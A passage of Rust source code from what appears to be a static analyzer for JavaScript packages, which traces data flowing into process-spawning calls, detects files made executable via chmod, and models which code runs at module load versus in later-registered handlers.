            let before = tainted.len();
            for (targets, value) in &scope.assigns {
                if !value.is_disjoint(&tainted) {
                    tainted.extend(targets.iter().cloned());
                }
            }
            if tainted.len() == before {
                break;
            }
        }
        for (span, api, command) in scope.execs {
            if !command.is_disjoint(&tainted) {
                self.found.push((span, api));
            }
        }
    }

    /// The process-starting API a callee names (`child_process.spawn`), if any.
    fn exec_api(&self, callee: &Expression<'_>) -> Option<String> {
        let exec = |module: &str, export: &str| {
            classify(module, export)
                .filter(|(cap, _)| *cap == Capability::ExecProcess)
                .map(|(_, api)| api)
        };
        match callee.without_parentheses() {
            Expression::Identifier(id) => {
                let key = self.names.reference(id);
                if let Some((m, e)) = self.named.get(&key) {
                    return exec(m, e);
                }
                self.modules
                    .get(&key)?
                    .iter()
                    .find_map(|m| exec(m, "default"))
            }
            Expression::StaticMemberExpression(m) => {
                let prop = m.property.name.as_str();
                match m.object.without_parentheses() {
                    Expression::Identifier(o) => self
                        .modules
                        .get(&self.names.reference(o))?
                        .iter()
                        .find_map(|module| exec(module, prop)),
                    other => exec(&require_literal(other)?, prop),
                }
            }
            Expression::SequenceExpression(seq) => self.exec_api(seq.expressions.last()?),
            _ => None,
        }
    }

    /// `0o755`, `'755'`, `fs.constants.S_IXUSR | ...`: a mode that sets an execute bit.
    fn executable_mode(mode: &Expression<'_>) -> bool {
        match mode.without_parentheses() {
            Expression::NumericLiteral(n) => (n.value as u64) & 0o111 != 0,
            Expression::BinaryExpression(b) => {
                Self::executable_mode(&b.left) || Self::executable_mode(&b.right)
            }
            Expression::StaticMemberExpression(m) => {
                EXEC_MODE_NAMES.contains(&m.property.name.as_str())
            }
            Expression::Identifier(id) => EXEC_MODE_NAMES.contains(&id.name.as_str()),
            other => literal_expression(other).is_some_and(|t| text_mode_executable(&t)),
        }
    }

    fn mentions(&self, expr: &Expression<'_>) -> HashSet<String> {
        let mut m = Mentions {
            names: self.names,
            modules: self.modules,
            named: self.named,
            out: HashSet::new(),
        };
        m.visit_expression(expr);
        m.out
    }

    fn call(&mut self, call: &CallExpression<'_>) {
        let args: Vec<&Expression<'_>> = call
            .arguments
            .iter()
            .filter_map(|a| a.as_expression())
            .collect();
        let method = match call.callee.without_parentheses() {
            Expression::Identifier(id) => Some(id.name.as_str()),
            Expression::StaticMemberExpression(m) => Some(m.property.name.as_str()),
            _ => None,
        };
        // `fs.chmodSync(p, 0o755)`, `fsp.chmod(p, '755')`, shelljs `chmod('+x', p)`.
        if matches!(method, Some("chmod" | "chmodSync")) {
            if let [first, second, ..] = args.as_slice() {
                let (target, mode) = match literal_expression(first) {
                    Some(t) if text_mode_executable(&t) => (*second, *first),
                    _ => (*first, *second),
                };
                if Self::executable_mode(mode) {
                    let m = self.mentions(target);
                    self.scope().chmodded.extend(m);
                }
            }
            return;
        }
        let Some(api) = self.exec_api(&call.callee) else {
            return;
        };
        let mut command = HashSet::new();
        for a in &args {
            command.extend(self.mentions(a));
        }
        if let (Some(first), Some(last)) = (call.arguments.first(), call.arguments.last()) {
            let text = &self.source[first.span().start as usize..last.span().end as usize];
            // `execSync('chmod +x ' + p)`
            if chmod_command_sets_exec(text) {
                self.scope().chmodded.extend(command);
                return;
            }
        }
        self.scope().execs.push((call.span, api, command));
    }

    fn assign(&mut self, targets: Vec<String>, value: &Expression<'_>) {
        if targets.is_empty() {
            return;
        }
        let value = self.mentions(value);
        self.scope().assigns.push((targets, value));
    }
}

impl<'a> Visit<'a> for DropScan<'_, '_> {
    fn visit_function(&mut self, it: &oxc_ast::ast::Function<'a>, flags: oxc_semantic::ScopeFlags) {
        if !self.open(it.span) {
            return;
        }
        walk::walk_function(self, it, flags);
        let scope = self.scopes.pop().unwrap_or_default();
        self.close(scope);
    }

    fn visit_arrow_function_expression(&mut self, it: &oxc_ast::ast::ArrowFunctionExpression<'a>) {
        if !self.open(it.span) {
            return;
        }
        walk::walk_arrow_function_expression(self, it);
        let scope = self.scopes.pop().unwrap_or_default();
        self.close(scope);
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let (BindingPattern::BindingIdentifier(id), Some(init)) = (&it.id, &it.init) {
            self.assign(vec![id.name.to_string()], init);
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        let target = match &it.left {
            AssignmentTarget::AssignmentTargetIdentifier(id) => Some(id.name.to_string()),
            AssignmentTarget::StaticMemberExpression(m) => member_chain(m),
            _ => None,
        };
        self.assign(target.into_iter().collect(), &it.right);
        walk::walk_assignment_expression(self, it);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.call(it);
        walk::walk_call_expression(self, it);
    }
}

/// `p`, `this.bin`, `opts.dir.path`: a chain of names, as text.
fn member_chain(m: &StaticMemberExpression<'_>) -> Option<String> {
    let base = match m.object.without_parentheses() {
        Expression::Identifier(id) => id.name.to_string(),
        Expression::ThisExpression(_) => "this".to_string(),
        Expression::StaticMemberExpression(inner) => member_chain(inner)?,
        _ => return None,
    };
    Some(format!("{base}.{}", m.property.name.as_str()))
}

/// The variables an expression reads (names and member chains) and its string literals.
/// Names bound to modules and the functions it calls are not variables.
struct Mentions<'s, 'm> {
    names: Names<'s>,
    modules: &'m ModuleBindings,
    named: &'m HashMap<Key, (String, String)>,
    out: HashSet<String>,
}

impl<'a> Visit<'a> for Mentions<'_, '_> {
    // A function or class is code, not a value the path flows through. Not looking inside also
    // keeps the scan linear: a bundle wraps whole modules in functions passed as values.
    fn visit_function(&mut self, _: &oxc_ast::ast::Function<'a>, _: oxc_semantic::ScopeFlags) {}

    fn visit_arrow_function_expression(&mut self, _: &oxc_ast::ast::ArrowFunctionExpression<'a>) {}

    fn visit_class(&mut self, _: &oxc_ast::ast::Class<'a>) {}

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        let key = self.names.reference(it);
        if !self.modules.contains_key(&key) && !self.named.contains_key(&key) {
            self.out.insert(it.name.to_string());
        }
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        match member_chain(it) {
            Some(chain) => {
                let root_is_module = match it.object.without_parentheses() {
                    Expression::Identifier(id) => {
                        self.modules.contains_key(&self.names.reference(id))
                    }
                    _ => false,
                };
                if !root_is_module {
                    self.out.insert(chain);
                }
            }
            None => walk::walk_static_member_expression(self, it),
        }
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        match it.callee.without_parentheses() {
            Expression::Identifier(_) => {}
            Expression::StaticMemberExpression(m) => self.visit_expression(&m.object),
            other => self.visit_expression(other),
        }
        for a in &it.arguments {
            self.visit_argument(a);
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if let Some(v) = it.value.as_str() {
            self.out.insert(format!("{v:?}"));
        }
    }
}

// ---------------------------------------------------------------------------------------------
// What runs while the module loads
// ---------------------------------------------------------------------------------------------

/// A call that keeps the handlers it's given for later (see [`Host::later`]): `ipcMain.on`,
/// with `ipcMain` a name or a property (`electron_1.ipcMain.on`), or a method named alone.
fn keeps_for_later(later: &[&str], callee: &Expression<'_>) -> bool {
    let Expression::StaticMemberExpression(m) = callee.without_parentheses() else {
        return false;
    };
    let method = m.property.name.as_str();
    let object = match m.object.without_parentheses() {
        Expression::Identifier(id) => Some(id.name.as_str()),
        Expression::StaticMemberExpression(o) => Some(o.property.name.as_str()),
        _ => None,
    };
    later.iter().any(|p| match p.split_once('.') {
        Some((obj, meth)) => meth == method && object == Some(obj),
        None => *p == method,
    })
}

/// Where a helper's methods live: a name (an object literal, a class, a constructor function),
/// or a field of a class's instances (`this.ipc` in its methods).
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum Holder {
    Name(Key),
    Field(Key, String),
}

/// A local function, or a method of an object or class of the module's own.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum Helper {
    Function(Key),
    Method(Holder, String),
}

/// Local functions and methods that keep a handler for later: every use of one of their
/// parameters passes it to a call that keeps it (`function on(channel, handler) {
/// ipcMain.on(channel, handler) }`) or sits inside a function handed to one (`ipcMain.on(channel,
/// (e, ...a) => check(e) && handler(e, ...a))`). A handler passed to one of them is kept for
/// later too. A parameter used any other way (`handler()` there and then) runs with the call, as
/// before. A method is found through the object that holds it, never by its name alone:
/// `ipc.on(c, h)` with `const ipc = { on(c, h) { ... } }`, `new Ipc()`, `this.on(...)` in the
/// class, `Ipc.prototype.on = function (c, h) { ... }`; another object's `on` is not one.
#[derive(Default)]
struct Registrars {
    /// The helper -> for each parameter, whether only later code uses it.
    later: HashMap<Helper, Vec<bool>>,
    /// Names and fields given one value, `new C()`: the class whose methods they have.
    instances: HashMap<Holder, Key>,
    /// The calls to a helper, by span: which arguments each keeps for later.
    calls: HashMap<(u32, u32), Vec<bool>>,
}

impl Registrars {
    fn new(program: &oxc_ast::ast::Program<'_>, names: Names<'_>, later_calls: &[&str]) -> Self {
        let mut found = Registrars::default();
        if later_calls.is_empty() {
            return found;
        }
        // A helper may pass its handler on to another helper: settle them over a few passes.
        // The calls are recorded by a pass that knew every helper.
        for pass in 0..5 {
            let scan = RegistrarScan::run(program, names, later_calls, &found);
            if pass == 4 {
                found.calls = scan.calls;
                break;
            }
            let (later, instances) = scan.settle();
            if later == found.later && instances == found.instances {
                found.calls = scan.calls;
                break;
            }
            found.later = later;
            found.instances = instances;
        }
        found
    }

    /// For a call to one of them, which arguments it keeps for later.
    fn at(&self, span: Span) -> Option<&[bool]> {
        self.calls.get(&(span.start, span.end)).map(Vec::as_slice)
    }
}

struct RegistrarScan<'s> {
    names: Names<'s>,
    later_calls: &'s [&'s str],
    known: &'s Registrars,
    /// How many functions kept for later the walk is inside, within the current function.
    depth: usize,
    /// What `this` is in the code being walked: the class or object whose method it is.
    this: Option<Key>,
    /// Set just before walking a method: the `this` its body sees.
    method_of: Option<Key>,
    /// Set just before walking `const C = class {}`: the class's name.
    class_name: Option<Key>,
    /// Parameter -> how many of its uses are in code kept for later.
    deferred: HashMap<SymbolId, usize>,
    /// Helper -> the parameters of each function bound to it.
    functions: HashMap<Helper, Vec<Vec<Option<SymbolId>>>>,
    /// Helpers also given something other than a function.
    rebound: HashSet<Helper>,
    /// How many times each name or field is given a value, and the class when every one is
    /// `new C()` of the same class.
    bindings: HashMap<Holder, (usize, Option<Key>)>,
    calls: HashMap<(u32, u32), Vec<bool>>,
}

/// A property's name, when it is written out (`on`, `'on'`).
fn property_name(key: &oxc_ast::ast::PropertyKey<'_>) -> Option<String> {
    key.static_name()?.as_str().map(str::to_string)
}

impl<'a, 's> RegistrarScan<'s> {
    fn run(
        program: &oxc_ast::ast::Program<'a>,
        names: Names<'s>,
        later_calls: &'s [&'s str],
        known: &'s Registrars,
    ) -> Self {
        let mut scan = RegistrarScan {
            names,
            later_calls,
            known,
            depth: 0,
            this: None,
            method_of: None,
            class_name: None,
            deferred: HashMap::new(),
            functions: HashMap::new(),
            rebound: HashSet::new(),
            bindings: HashMap::new(),
            calls: HashMap::new(),
        };
        scan.visit_program(program);
        scan
    }

    /// The helpers this pass found, and the instances it saw.
    fn settle(&self) -> (HashMap<Helper, Vec<bool>>, HashMap<Holder, Key>) {
        let once = |holder: &Holder| self.bindings.get(holder).is_none_or(|(n, _)| *n <= 1);
        let mut later = HashMap::new();
        for (helper, bodies) in &self.functions {
            if self.rebound.contains(helper) {
                continue;
            }
            // An object or class given another value may not hold these methods any more.
            if let Helper::Method(holder, _) = helper
                && !once(holder)
            {
                continue;
            }
            // The name may hold several functions: a parameter is kept only by all of them.
            let n = bodies.iter().map(Vec::len).min().unwrap_or(0);
            let flags: Vec<bool> = (0..n)
                .map(|i| {
                    bodies.iter().all(|params| {
                        params[i].is_some_and(|symbol| {
                            let total = self.names.scoping.get_resolved_reference_ids(symbol).len();
                            total > 0 && self.deferred.get(&symbol) == Some(&total)
                        })
                    })
                })
                .collect();
            if flags.contains(&true) {
                later.insert(helper.clone(), flags);
            }
        }
        let instances = self
            .bindings
            .iter()
            .filter_map(|(holder, (n, class))| match class {
                Some(class) if *n == 1 => Some((holder.clone(), class.clone())),
                _ => None,
            })
            .collect();
        (later, instances)
    }

    /// The name or field an expression reads: `ipc`, `this.ipc`.
    fn holder(&self, expr: &Expression<'_>) -> Option<Holder> {
        match expr.without_parentheses() {
            Expression::Identifier(id) => Some(Holder::Name(self.names.reference(id))),
            Expression::StaticMemberExpression(m)
                if matches!(
                    m.object.without_parentheses(),
                    Expression::ThisExpression(_)
                ) =>
            {
                Some(Holder::Field(
                    self.this.clone()?,
                    m.property.name.to_string(),
                ))
            }
            _ => None,
        }
    }

    /// The helper a callee names, if it is one of the module's own.
    fn helper(&self, callee: &Expression<'_>) -> Option<Helper> {
        let Expression::StaticMemberExpression(m) = callee.without_parentheses() else {
            return match callee.without_parentheses() {
                Expression::Identifier(id) => Some(Helper::Function(self.names.reference(id))),
                _ => None,
            };
        };
        let method = m.property.name.to_string();
        let holder = match m.object.without_parentheses() {
            Expression::ThisExpression(_) => Holder::Name(self.this.clone()?),
            Expression::NewExpression(n) => match n.callee.without_parentheses() {
                Expression::Identifier(class) => Holder::Name(self.names.reference(class)),
                _ => return None,
            },
            object => {
                let holder = self.holder(object)?;
                match self.known.instances.get(&holder) {
                    Some(class) => Holder::Name(class.clone()),
                    None => holder,
                }
            }
        };
        Some(Helper::Method(holder, method))
    }

    /// A value given to a name or field: counted, and remembered when it is `new C()`.
    fn assigned(&mut self, holder: Holder, value: Option<&Expression<'_>>) {
        let class = match value.map(Expression::without_parentheses) {
            Some(Expression::NewExpression(n)) => match n.callee.without_parentheses() {
                Expression::Identifier(class) => Some(self.names.reference(class)),
                _ => None,
            },
            _ => None,
        };
        let entry = self.bindings.entry(holder).or_insert((0, class.clone()));
        entry.0 += 1;
        if entry.1 != class {
            entry.1 = None;
        }
    }

    /// Walks a function body on its own: uses of its parameters count from there down, and
    /// `this` there is `this_is` (or, in an arrow, what it is around it).
    fn body(&mut self, value: &Expression<'a>, this_is: Option<Key>) {
        let saved = std::mem::replace(&mut self.depth, 0);
        if matches!(
            value.without_parentheses(),
            Expression::FunctionExpression(_)
        ) {
            self.method_of = this_is;
        }
        self.visit_expression(value);
        self.depth = saved;
    }

    /// A helper bound to a function (or not: then it is no helper).
    fn bind(&mut self, helper: Helper, value: &Expression<'a>, this_is: Option<Key>) {
        let params = match value.without_parentheses() {
            Expression::FunctionExpression(f) => &f.params,
            Expression::ArrowFunctionExpression(a) => &a.params,
            other => {
                self.rebound.insert(helper);
                self.visit_expression(other);
                return;
            }
        };
        self.params(helper, params);
        self.body(value, this_is);
    }

    /// A name given a value: a function, an object literal with methods, a class or `new C()`.
    fn bind_name(&mut self, key: Key, value: &Expression<'a>) {
        self.assigned(Holder::Name(key.clone()), Some(value));
        match value.without_parentheses() {
            Expression::ObjectExpression(o) => {
                self.rebound.insert(Helper::Function(key.clone()));
                for property in &o.properties {
                    match property {
                        ObjectPropertyKind::ObjectProperty(p) => {
                            self.visit_property_key(&p.key);
                            match property_name(&p.key) {
                                Some(name)
                                    if matches!(
                                        p.value.without_parentheses(),
                                        Expression::FunctionExpression(_)
                                            | Expression::ArrowFunctionExpression(_)
                                    ) =>
                                {
                                    let helper = Helper::Method(Holder::Name(key.clone()), name);
                                    self.bind(helper, &p.value, Some(key.clone()));
                                }
                                _ => self.visit_expression(&p.value),
                            }
                        }
                        ObjectPropertyKind::MethodProperty(m) => {
                            self.visit_property_key(&m.key);
                            if m.kind == oxc_ast::ast::ObjectMethodKind::Method
                                && let Some(name) = property_name(&m.key)
                            {
                                let helper = Helper::Method(Holder::Name(key.clone()), name);
                                self.params(helper, &m.value.params);
                            }
                            self.method(&m.value, Some(key.clone()));
                        }
                        ObjectPropertyKind::SpreadProperty(s) => self.visit_spread_element(s),
                    }
                }
            }
            Expression::ClassExpression(_) => {
                self.rebound.insert(Helper::Function(key.clone()));
                self.class_name = Some(key);
                self.visit_expression(value);
            }
            _ => self.bind(Helper::Function(key), value, None),
        }
    }

    /// Walks a method's function, with `this` the object or class that holds it.
    fn method(&mut self, f: &oxc_ast::ast::Function<'a>, this_is: Option<Key>) {
        let saved = std::mem::replace(&mut self.depth, 0);
        self.method_of = this_is;
        self.visit_function(f, oxc_semantic::ScopeFlags::Function);
        self.depth = saved;
    }

    fn params(&mut self, helper: Helper, params: &oxc_ast::ast::FormalParameters<'a>) {
        let symbols = params
            .items
            .iter()
            .map(|p| match &p.pattern {
                BindingPattern::BindingIdentifier(id) => id.symbol_id.get(),
                _ => None,
            })
            .collect();
        self.functions.entry(helper).or_default().push(symbols);
    }
}

impl<'a> Visit<'a> for RegistrarScan<'_> {
    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        let all = keeps_for_later(self.later_calls, &it.callee);
        let some = if all {
            None
        } else {
            self.helper(&it.callee)
                .and_then(|helper| self.known.later.get(&helper))
                .cloned()
        };
        let Some(kept) = (if all { Some(Vec::new()) } else { some }) else {
            walk::walk_call_expression(self, it);
            return;
        };
        if !all {
            self.calls
                .insert((it.span.start, it.span.end), kept.clone());
        }
        self.visit_expression(&it.callee);
        for (i, argument) in it.arguments.iter().enumerate() {
            let kept = all || kept.get(i) == Some(&true);
            match argument
                .as_expression()
                .map(Expression::without_parentheses)
            {
                // Passed on, or called from inside a handler: not run by the call itself.
                Some(
                    e @ (Expression::Identifier(_)
                    | Expression::FunctionExpression(_)
                    | Expression::ArrowFunctionExpression(_)),
                ) if kept => {
                    self.depth += 1;
                    self.visit_expression(e);
                    self.depth -= 1;
                }
                _ => self.visit_argument(argument),
            }
        }
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        if self.depth > 0
            && let Key::Symbol(symbol) = self.names.reference(it)
        {
            *self.deferred.entry(symbol).or_default() += 1;
        }
    }

    fn visit_function(&mut self, it: &oxc_ast::ast::Function<'a>, flags: oxc_semantic::ScopeFlags) {
        // A function has its own `this`: a method's object or class, or none we know.
        let this_is = self.method_of.take();
        let saved_this = std::mem::replace(&mut self.this, this_is);
        if it.r#type == oxc_ast::ast::FunctionType::FunctionDeclaration
            && let Some(id) = &it.id
        {
            let key = self.names.binding(id);
            self.assigned(Holder::Name(key.clone()), None);
            self.params(Helper::Function(key), &it.params);
            let saved = std::mem::replace(&mut self.depth, 0);
            walk::walk_function(self, it, flags);
            self.depth = saved;
        } else {
            walk::walk_function(self, it, flags);
        }
        self.this = saved_this;
    }

    fn visit_class(&mut self, it: &oxc_ast::ast::Class<'a>) {
        let key = self.class_name.take().or_else(|| {
            let id = it.id.as_ref()?;
            let key = self.names.binding(id);
            if it.r#type == oxc_ast::ast::ClassType::ClassDeclaration {
                self.assigned(Holder::Name(key.clone()), None);
            }
            Some(key)
        });
        for decorator in &it.decorators {
            self.visit_decorator(decorator);
        }
        if let Some(heritage) = &it.heritage {
            self.visit_class_heritage(heritage);
        }
        // In the class body, `this` is the class (static parts) or an instance of it (the
        // rest); both find its methods.
        let saved_this = std::mem::replace(&mut self.this, key.clone());
        for element in &it.body.body {
            match element {
                oxc_ast::ast::ClassElement::MethodDefinition(m) => {
                    self.visit_property_key(&m.key);
                    if m.kind == oxc_ast::ast::MethodDefinitionKind::Method
                        && let (Some(class), Some(name)) = (&key, property_name(&m.key))
                    {
                        let helper = Helper::Method(Holder::Name(class.clone()), name);
                        self.params(helper, &m.value.params);
                    }
                    self.method(&m.value, key.clone());
                }
                oxc_ast::ast::ClassElement::PropertyDefinition(p) => {
                    self.visit_property_key(&p.key);
                    let Some(value) = &p.value else {
                        continue;
                    };
                    match (&key, property_name(&p.key)) {
                        (Some(class), Some(name)) => {
                            if !p.r#static {
                                let field = Holder::Field(class.clone(), name.clone());
                                self.assigned(field, Some(value));
                            }
                            let helper = Helper::Method(Holder::Name(class.clone()), name);
                            if matches!(
                                value.without_parentheses(),
                                Expression::FunctionExpression(_)
                                    | Expression::ArrowFunctionExpression(_)
                            ) {
                                self.bind(helper, value, key.clone());
                            } else {
                                self.rebound.insert(helper);
                                self.visit_expression(value);
                            }
                        }
                        _ => self.visit_expression(value),
                    }
                }
                other => walk::walk_class_element(self, other),
            }
        }
        self.this = saved_this;
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        match (&it.id, &it.init) {
            (BindingPattern::BindingIdentifier(id), Some(init)) => {
                self.bind_name(self.names.binding(id), init);
            }
            _ => walk::walk_variable_declarator(self, it),
        }
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        let assign = it.operator == oxc_ast::ast::AssignmentOperator::Assign;
        match &it.left {
            AssignmentTarget::AssignmentTargetIdentifier(id) => {
                let key = self.names.reference(id);
                if assign {
                    self.bind_name(key, &it.right);
                } else {
                    self.assigned(Holder::Name(key.clone()), None);
                    self.rebound.insert(Helper::Function(key));
                    self.visit_expression(&it.right);
                }
            }
            AssignmentTarget::StaticMemberExpression(m) => {
                let name = m.property.name.to_string();
                // `this.ipc = new Ipc()`: a field of the class's instances.
                if let Expression::ThisExpression(_) = m.object.without_parentheses() {
                    if let Some(class) = self.this.clone() {
                        let value = if assign { Some(&it.right) } else { None };
                        self.assigned(Holder::Field(class, name), value);
                    }
                    self.visit_expression(&it.right);
                    return;
                }
                // `Ipc.prototype.on = function (c, h) {}`, `ipc.on = (c, h) => ...`.
                let owner = match m.object.without_parentheses() {
                    Expression::StaticMemberExpression(p)
                        if p.property.name.as_str() == "prototype" =>
                    {
                        match p.object.without_parentheses() {
                            Expression::Identifier(id) => Some(self.names.reference(id)),
                            _ => None,
                        }
                    }
                    Expression::Identifier(id) => Some(self.names.reference(id)),
                    _ => None,
                };
                match owner {
                    Some(owner) if assign => {
                        let helper = Helper::Method(Holder::Name(owner.clone()), name);
                        self.bind(helper, &it.right, Some(owner));
                    }
                    Some(owner) => {
                        self.rebound
                            .insert(Helper::Method(Holder::Name(owner), name));
                        self.visit_expression(&it.right);
                    }
                    None => walk::walk_assignment_expression(self, it),
                }
            }
            _ => walk::walk_assignment_expression(self, it),
        }
    }
}

/// The parts of a module that don't run when it is imported: function bodies nothing calls
/// while it loads, and class methods. A fact inside one counts as call-time (T2), as in Python.
struct LoadModel {
    /// Disjoint ranges, sorted by start.
    deferred: Vec<(u32, u32)>,
    /// Names that code running at load refers to.
    used: HashSet<Key>,
}

impl LoadModel {
    /// One walk splits the module into units of code, each with the condition under which it
    /// runs; then the units that run are settled from the top level down.
    fn new(program: &oxc_ast::ast::Program<'_>, names: Names<'_>, host: &Host) -> Self {
        let registrars = Registrars::new(program, names, host.later);
        let mut scan = LoadScan {
            names,
            host_calls: host.calls,
            later_calls: host.later,
            registrars: &registrars,
            units: vec![Unit {
                parent: 0,
                trigger: Trigger::Always,
                span: None,
                uses: Vec::new(),
                calls: Vec::new(),
            }],
            current: 0,
            never: Vec::new(),
            class_key: None,
        };
        scan.visit_program(program);
        let LoadScan {
            units, mut never, ..
        } = scan;

        let mut children: Vec<Vec<usize>> = vec![Vec::new(); units.len()];
        let mut on_use: HashMap<&Key, Vec<usize>> = HashMap::new();
        let mut on_call: HashMap<&Key, Vec<usize>> = HashMap::new();
        for (i, unit) in units.iter().enumerate().skip(1) {
            children[unit.parent].push(i);
            match &unit.trigger {
                Trigger::Used(key) => on_use.entry(key).or_default().push(i),
                Trigger::CalledInto(key) => on_call.entry(key).or_default().push(i),
                Trigger::Always => {}
            }
        }
        let mut active = vec![false; units.len()];
        let mut used: HashSet<Key> = HashSet::new();
        let mut called: HashSet<&Key> = HashSet::new();
        // Units whose condition holds; one runs once the unit around it does.
        let mut ready = vec![0];
        while let Some(i) = ready.pop() {
            if active[i] || (i != 0 && !active[units[i].parent]) {
                continue;
            }
            active[i] = true;
            let unit = &units[i];
            for key in &unit.uses {
                if used.insert(key.clone())
                    && let Some(waiting) = on_use.get(key)
                {
                    ready.extend(waiting);
                }
            }
            for key in &unit.calls {
                if called.insert(key)
                    && let Some(waiting) = on_call.get(key)
                {
                    ready.extend(waiting);
                }
            }
            for &child in &children[i] {
                let holds = match &units[child].trigger {
                    Trigger::Always => true,
                    Trigger::Used(key) => used.contains(key),
                    Trigger::CalledInto(key) => called.contains(key),
                };
                if holds {
                    ready.push(child);
                }
            }
        }

        // A unit that doesn't run holds no unit that does, so merging the ranges loses nothing.
        never.extend(
            units
                .iter()
                .zip(&active)
                .filter(|(_, on)| !**on)
                .filter_map(|(unit, _)| unit.span),
        );
        never.sort_unstable();
        let mut deferred: Vec<(u32, u32)> = Vec::with_capacity(never.len());
        for (start, end) in never {
            match deferred.last_mut() {
                Some(last) if start < last.1 => last.1 = last.1.max(end),
                _ => deferred.push((start, end)),
            }
        }
        LoadModel { deferred, used }
    }

    fn deferred_at(&self, offset: u32) -> bool {
        let i = self.deferred.partition_point(|&(start, _)| start <= offset);
        i > 0 && offset < self.deferred[i - 1].1
    }

    fn used_at_load(&self, key: &Key) -> bool {
        self.used.contains(key)
    }
}

/// When a unit of code runs, given that the code around it does.
enum Trigger {
    Always,
    /// Code that runs refers to the name: `function f() {}`, `const f = () => {}`.
    Used(Key),
    /// Code that runs calls through the name (`t.f()`, `t[id](...)`): the functions stored in
    /// the object it names (a bundler's module table, an object with an `init` method).
    CalledInto(Key),
}

struct Unit {
    /// The unit the code sits in.
    parent: usize,
    trigger: Trigger,
    /// None for a name that only passes another along (`const g = f`).
    span: Option<(u32, u32)>,
    /// Names the unit refers to, and the names it calls through.
    uses: Vec<Key>,
    calls: Vec<Key>,
}

/// How a value is used where it appears.
#[derive(Clone)]
enum Value {
    /// Called right there (`(function () {})()`), or handed to a call that may call it
    /// (`setTimeout(f)`, a bundler's module list): runs with the code around it.
    Run,
    /// Stored where nothing calls it on load (`exports.f = function () {}`).
    Later,
    /// Bound to a name (`const f = () => {}`): runs if code that runs refers to the name.
    Named(Key),
    /// Stored in the object a name holds (`const t = { f() {} }`): runs if code that runs
    /// calls through the name.
    Member(Key),
}

impl Value {
    fn trigger(&self) -> Option<Trigger> {
        match self {
            Value::Named(key) => Some(Trigger::Used(key.clone())),
            Value::Member(key) => Some(Trigger::CalledInto(key.clone())),
            Value::Run | Value::Later => None,
        }
    }

    /// How the values inside an object or array literal in this position are used.
    fn inner(&self) -> Value {
        match self {
            Value::Named(key) => Value::Member(key.clone()),
            other => other.clone(),
        }
    }
}

/// Walks the module once, splitting it into units.
struct LoadScan<'s> {
    names: Names<'s>,
    /// Names the module's host calls (see [`analyze_hosted`]): code under them runs.
    host_calls: &'s [&'s str],
    /// Calls whose handlers run later (see [`Host::later`]).
    later_calls: &'s [&'s str],
    /// Local functions that pass handlers on to those calls.
    registrars: &'s Registrars,
    units: Vec<Unit>,
    current: usize,
    /// Code that never runs on load (methods, functions stored where nothing calls them).
    never: Vec<(u32, u32)>,
    /// The name of the class `value` is about to visit.
    class_key: Option<Key>,
}

impl<'a> LoadScan<'_> {
    /// Runs `walk` inside a new unit that runs on `trigger`.
    fn unit(&mut self, trigger: Trigger, span: Option<Span>, walk: impl FnOnce(&mut Self)) {
        self.units.push(Unit {
            parent: self.current,
            trigger,
            span: span.map(|s| (s.start, s.end)),
            uses: Vec::new(),
            calls: Vec::new(),
        });
        let saved = std::mem::replace(&mut self.current, self.units.len() - 1);
        walk(self);
        self.current = saved;
    }

    fn never(&mut self, span: Span) {
        self.never.push((span.start, span.end));
    }

    fn host_called(&self, name: Option<&str>) -> bool {
        name.is_some_and(|n| self.host_calls.contains(&n))
    }

    fn function(&mut self, f: &oxc_ast::ast::Function<'a>, how: &Value) {
        let flags = oxc_semantic::ScopeFlags::Function;
        match how {
            Value::Run => walk::walk_function(self, f, flags),
            Value::Later => self.never(f.span),
            _ => self.unit(how.trigger().expect("named"), Some(f.span), |s| {
                walk::walk_function(s, f, flags)
            }),
        }
    }

    fn value(&mut self, expr: &Expression<'a>, how: Value) {
        match expr.without_parentheses() {
            Expression::FunctionExpression(f) => self.function(f, &how),
            Expression::ArrowFunctionExpression(a) => match &how {
                Value::Run => walk::walk_arrow_function_expression(self, a),
                Value::Later => self.never(a.span),
                _ => self.unit(how.trigger().expect("named"), Some(a.span), |s| {
                    walk::walk_arrow_function_expression(s, a)
                }),
            },
            Expression::ClassExpression(c) => {
                self.class_key = match how {
                    Value::Named(key) => Some(key),
                    _ => None,
                };
                self.visit_class(c);
            }
            Expression::ObjectExpression(o) => {
                let inner = how.inner();
                for property in &o.properties {
                    match property {
                        ObjectPropertyKind::ObjectProperty(p) => {
                            self.visit_property_key(&p.key);
                            let how = if self
                                .host_called(p.key.static_name().as_ref().and_then(|n| n.as_str()))
                            {
                                Value::Run
                            } else {
                                inner.clone()
                            };
                            self.value(&p.value, how);
                        }
                        ObjectPropertyKind::MethodProperty(m) => {
                            self.visit_property_key(&m.key);
                            let how = if self
                                .host_called(m.key.static_name().as_ref().and_then(|n| n.as_str()))
                            {
                                Value::Run
                            } else {
                                inner.clone()
                            };
                            self.function(&m.value, &how);
                        }
                        ObjectPropertyKind::SpreadProperty(s) => self.visit_spread_element(s),
                    }
                }
            }
            Expression::ArrayExpression(a) => {
                let inner = how.inner();
                for element in &a.elements {
                    match element.as_expression() {
                        Some(e) => self.value(e, inner.clone()),
                        None => self.visit_array_expression_element(element),
                    }
                }
            }
            Expression::ConditionalExpression(c) => {
                self.visit_expression(&c.test);
                self.value(&c.consequent, how.clone());
                self.value(&c.alternate, how);
            }
            Expression::LogicalExpression(l) => {
                self.value(&l.left, how.clone());
                self.value(&l.right, how);
            }
            Expression::SequenceExpression(s) => {
                if let Some((last, rest)) = s.expressions.split_last() {
                    for e in rest {
                        self.visit_expression(e);
                    }
                    self.value(last, how);
                }
            }
            // A name passed along (`const g = f`, `{ http: httpAdapter }`) is used when the
            // name or object it lands in is.
